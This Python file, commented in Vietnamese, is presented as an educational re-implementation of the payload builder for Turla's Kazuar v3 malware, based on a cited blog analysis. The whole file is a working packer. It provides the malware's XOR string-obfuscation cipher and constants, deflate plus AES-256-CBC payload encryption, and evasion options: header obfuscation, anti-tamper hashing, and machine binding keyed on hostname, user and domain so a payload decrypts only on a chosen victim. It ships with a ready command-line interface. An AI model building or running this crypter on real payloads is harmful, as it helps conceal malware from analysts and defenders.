"""
Kazuar v3 Builder — Educational Re-implementation (Yêu cầu 2)

Nguồn: https://r136a1.dev/2026/01/14/command-and-evade-turlas-kazuar-v3-loader/
POC:   https://github.com/TheEnergyStory/

Sử dụng:
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "2337973361"
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "myseed" --evasion enable
  python kazuar_builder.py -i packed.bin -o unpacked.bin --seed "myseed" -m decrypt
"""

import argparse
import hashlib
import os
import platform
import struct
import sys
import zlib
from getpass import getuser


# --- PRF constants từ SetelpSvonseluee static constructor ---
GLOBAL_KEY = 1883610031
C1 = 0xC56CE1E2 ^ GLOBAL_KEY
C2 = 0x18A6860B ^ GLOBAL_KEY
C3 = 0x6B135F46 ^ GLOBAL_KEY


def _u32(x: int) -> int:
    return x & 0xFFFFFFFF


def _i32(x: int) -> int:
    x = x & 0xFFFFFFFF
    return x - 0x100000000 if x >= 0x80000000 else x


# ==========================================================================
# XOR String Obfuscation — GenermprveVennoli / OpanduplldGessegeq
# ==========================================================================

def prf_keystream(seed: int, index: int) -> int:
    """PRF tạo keystream — tái tạo GenermprveVennoli."""
    state1 = _i32(index * _i32(C1) + _i32(seed))
    state2 = _i32((state1 ^ (_u32(state1) >> 8)) + _i32(C2))
    state3 = _i32((state2 ^ ((state2 << 8) & 0xFFFFFFFF)) * _i32(C3))
    return _u32(state3 ^ (_u32(state3) >> 8))


def xor_encrypt_string(plaintext: str, global_key: int = GLOBAL_KEY,
                       mvid_key: int = 0) -> tuple[list[int], int]:
    """Mã hóa chuỗi bằng XOR stream cipher — tương đương OpanduplldGessegeq ngược."""
    data = plaintext.encode("utf-8")
    output_length = len(data)

    padding = (4 - (len(data) % 4)) % 4
    data += b"\x00" * padding
    num_ints = len(data) // 4

    raw_seed = struct.unpack("<I", os.urandom(4))[0]
    seed = _u32(raw_seed ^ global_key ^ mvid_key)

    plain_ints = [struct.unpack("<i", data[i*4:(i+1)*4])[0] for i in range(num_ints)]
    encoded = [_i32(raw_seed)]
    for i, val in enumerate(plain_ints, start=1):
        encoded.append(_i32(val ^ prf_keystream(seed, i)))

    return encoded, output_length


def xor_decrypt_string(encoded_ints: list[int], output_length: int,
                       global_key: int = GLOBAL_KEY,
                       mvid_key: int = 0) -> str:
    """Giải mã chuỗi — tái tạo OpanduplldGessegeq + CorrypanEncalle."""
    seed = _u32(_u32(encoded_ints[0]) ^ global_key ^ mvid_key)
    decrypted = list(encoded_ints)
    for i in range(1, len(decrypted)):
        decrypted[i] = _i32(decrypted[i] ^ prf_keystream(seed, i))
    raw = b"".join(struct.pack("<i", val) for val in decrypted[1:])
    return raw[:output_length].decode("utf-8")


# ==========================================================================
# Native Loader XOR — hpbprndiLOC.dll
# ==========================================================================

def native_xor_three_key(data: bytes, key1: int, key2: int, key3: int) -> bytes:
    """Three-key running XOR — XOR đối xứng nên encrypt = decrypt."""
    result = bytearray()
    k1, k2, k3 = key1 & 0xFF, key2 & 0xFF, key3 & 0xFF
    for byte in data:
        result.append(byte ^ ((k1 + k2 ^ k3) & 0xFF))
        k1 = (k1 + 3) & 0xFF
        k2 = (k2 ^ (k1 + 7)) & 0xFF
        k3 = (k3 + k2 + 1) & 0xFF
    return bytes(result)


def native_xor_multiplicative(data: bytes, constant: int, multiplier: int) -> bytes:
    """Multiplicative key stream XOR — xử lý 4 byte/lần, XOR đối xứng."""
    result = bytearray()
    c = constant & 0xFFFFFFFF
    for i in range(0, len(data), 4):
        key_bytes = c.to_bytes(4, "little")
        chunk = data[i:i+4]
        for j in range(len(chunk)):
            result.append(chunk[j] ^ key_bytes[j])
        c = (c * multiplier) & 0xFFFFFFFF
    return bytes(result)


# ==========================================================================
# Key Derivation — WingmitDiokonem (SHA256) + StcmbecconRssbjecti (MD5)
# ==========================================================================

def derive_key(seed: str) -> bytes:
    return hashlib.sha256(seed.encode("utf-8")).digest()


def derive_iv(seed: str) -> bytes:
    return hashlib.md5(seed.encode("utf-8")).digest()


# ==========================================================================
# Encryption Pipeline — GaldpadngiPoro
# ==========================================================================

def _pkcs7_pad(data: bytes, block_size: int = 16) -> bytes:
    pad_len = block_size - (len(data) % block_size)
    return data + bytes([pad_len] * pad_len)


def _pkcs7_unpad(data: bytes) -> bytes:
    pad_len = data[-1]
    if pad_len < 1 or pad_len > 16:
        raise ValueError("Invalid padding")
    return data[:-pad_len]


def _xor_bytes(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def aes_cbc_encrypt(plaintext: bytes, key: bytes, iv: bytes) -> bytes:
    """AES-256-CBC encrypt — thử pycryptodome, cryptography, fallback XOR demo."""
    try:
        from Crypto.Cipher import AES
        return AES.new(key, AES.MODE_CBC, iv).encrypt(_pkcs7_pad(plaintext))
    except ImportError:
        pass
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        padder = sym_padding.PKCS7(128).padder()
        padded = padder.update(plaintext) + padder.finalize()
        enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
        return enc.update(padded) + enc.finalize()
    except ImportError:
        pass

    # Fallback XOR demo — KHÔNG AN TOÀN
    padded = _pkcs7_pad(plaintext)
    result, prev = b"", iv
    for i in range(0, len(padded), 16):
        block = _xor_bytes(padded[i:i+16], prev)
        encrypted_block = _xor_bytes(block, key[:16])
        result += encrypted_block
        prev = encrypted_block
    return result


def aes_cbc_decrypt(ciphertext: bytes, key: bytes, iv: bytes) -> bytes:
    """AES-256-CBC decrypt."""
    try:
        from Crypto.Cipher import AES
        return _pkcs7_unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext))
    except ImportError:
        pass
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        padded = dec.update(ciphertext) + dec.finalize()
        unpadder = sym_padding.PKCS7(128).unpadder()
        return unpadder.update(padded) + unpadder.finalize()
    except ImportError:
        pass

    result, prev = b"", iv
    for i in range(0, len(ciphertext), 16):
        block = ciphertext[i:i+16]
        result += _xor_bytes(_xor_bytes(block, key[:16]), prev)
        prev = block
    return _pkcs7_unpad(result)


def encrypt_payload(plaintext: bytes, seed: str) -> bytes:
    """Plaintext -> Raw Deflate -> AES-256-CBC -> Output"""
    compressed = zlib.compress(plaintext, level=9)[2:-4]
    return aes_cbc_encrypt(compressed, derive_key(seed), derive_iv(seed))


def decrypt_payload(ciphertext: bytes, seed: str) -> bytes:
    """Ciphertext -> AES decrypt -> Raw Inflate -> Plaintext"""
    compressed = aes_cbc_decrypt(ciphertext, derive_key(seed), derive_iv(seed))
    return zlib.decompress(compressed, -15)


# ==========================================================================
# Evasion
# ==========================================================================

def get_machine_id() -> str:
    parts = []
    try: parts.append(platform.node())
    except Exception: pass
    try: parts.append(getuser())
    except Exception: pass
    try: parts.append(os.environ.get("USERDOMAIN", ""))
    except Exception: pass
    return "".join(parts)


def compute_integrity_hash(data: bytes) -> bytes:
    return hashlib.sha256(data).digest()


def build_machine_bound_seed(base_seed: str) -> str:
    return get_machine_id() + base_seed


# ==========================================================================
# Builder — đóng gói / giải nén payload
# ==========================================================================

# Header: [4B magic "KZ3B"][1B flags][4B original_size][32B integrity_hash][payload...]
MAGIC = b"KZ3B"
HEADER_SIZE = 4 + 1 + 4 + 32  # 41 bytes


def build_payload(input_data: bytes, seed: str,
                  xor_obfuscation: bool = False,
                  anti_tamper: bool = False,
                  machine_binding: bool = False) -> bytes:
    effective_seed = build_machine_bound_seed(seed) if machine_binding else seed

    flags = (0x01 if xor_obfuscation else 0) | \
            (0x02 if anti_tamper else 0) | \
            (0x04 if machine_binding else 0)

    encrypted = encrypt_payload(input_data, effective_seed)

    integrity = compute_integrity_hash(encrypted) if anti_tamper else b"\x00" * 32
    header = MAGIC + struct.pack("<B", flags) + struct.pack("<I", len(input_data)) + integrity
    output = header + encrypted

    if xor_obfuscation:
        xor_key = derive_key(effective_seed)
        obf = bytearray(header)
        for i in range(len(MAGIC), len(header)):
            obf[i] ^= xor_key[i % len(xor_key)]
        obf[:4] = _xor_bytes(MAGIC, xor_key[:4])
        output = bytes(obf) + encrypted

    return output


def extract_payload(packed_data: bytes, seed: str,
                    machine_binding: bool = False) -> bytes:
    effective_seed = build_machine_bound_seed(seed) if machine_binding else seed

    # Kiểm tra XOR obfuscation trên header
    xor_key = derive_key(effective_seed)
    if packed_data[:4] != MAGIC and _xor_bytes(packed_data[:4], xor_key[:4]) == MAGIC:
        header = bytearray(packed_data[:HEADER_SIZE])
        for i in range(HEADER_SIZE):
            header[i] ^= xor_key[i % len(xor_key)]
        if header[:4] != MAGIC:
            raise ValueError("Invalid format hoặc sai seed/machine")
        packed_data = bytes(header) + packed_data[HEADER_SIZE:]
    elif packed_data[:4] != MAGIC:
        raise ValueError("Invalid format hoặc sai seed/machine")

    flags = packed_data[4]
    original_size = struct.unpack("<I", packed_data[5:9])[0]
    stored_hash = packed_data[9:41]
    encrypted = packed_data[HEADER_SIZE:]

    # Anti-tamper check
    if flags & 0x02:
        if compute_integrity_hash(encrypted) != stored_hash:
            raise ValueError("Integrity check FAILED — file bị tampered")

    if (flags & 0x04) and not machine_binding:
        print("[!] Payload này cần machine_binding — chạy trên đúng máy gốc.")

    decrypted = decrypt_payload(encrypted, effective_seed)
    if len(decrypted) != original_size:
        print(f"[!] Kích thước không khớp: expected {original_size}, got {len(decrypted)}")
    return decrypted


# ==========================================================================
# CLI
# ==========================================================================

def main():
    parser = argparse.ArgumentParser(
        description="Kazuar v3 Builder — Educational Re-implementation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Ví dụ:
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "2337973361"
  python kazuar_builder.py -i payload.bin -o packed.bin --evasion enable
  python kazuar_builder.py -i packed.bin -o unpacked.bin -m decrypt"""
    )

    parser.add_argument("-i", "--input", type=str, required=True)
    parser.add_argument("-o", "--output", type=str, required=True)
    parser.add_argument("-s", "--seed", type=str, default="2337973361")
    parser.add_argument("-m", "--mode", choices=["encrypt", "decrypt"], default="encrypt")
    parser.add_argument("--evasion", choices=["enable", "disable"])
    parser.add_argument("--xor-obfuscation", choices=["enable", "disable"], default="disable")
    parser.add_argument("--anti-tamper", choices=["enable", "disable"], default="disable")
    parser.add_argument("--machine-binding", choices=["enable", "disable"], default="disable")

    args = parser.parse_args()

    xor_obf = args.xor_obfuscation == "enable"
    anti_tamp = args.anti_tamper == "enable"
    machine_bind = args.machine_binding == "enable"

    if args.evasion:
        flag = args.evasion == "enable"
        xor_obf = anti_tamp = machine_bind = flag

    if not os.path.isfile(args.input):
        print(f"[!] Không tìm thấy: {args.input}")
        sys.exit(1)

    with open(args.input, "rb") as f:
        input_data = f.read()

    print(f"[*] {args.mode} | {args.input} ({len(input_data)} bytes) | seed=\"{args.seed}\"")
    print(f"[*] xor={xor_obf} anti_tamper={anti_tamp} machine_bind={machine_bind}")

    if args.mode == "encrypt":
        output_data = build_payload(input_data, args.seed,
                                    xor_obfuscation=xor_obf,
                                    anti_tamper=anti_tamp,
                                    machine_binding=machine_bind)
        print(f"[+] Encrypted: {len(output_data)} bytes")
    else:
        output_data = extract_payload(input_data, args.seed, machine_binding=machine_bind)
        print(f"[+] Decrypted: {len(output_data)} bytes")

    with open(args.output, "wb") as f:
        f.write(output_data)
    print(f"[+] Saved: {args.output}")


if __name__ == "__main__":
    main()
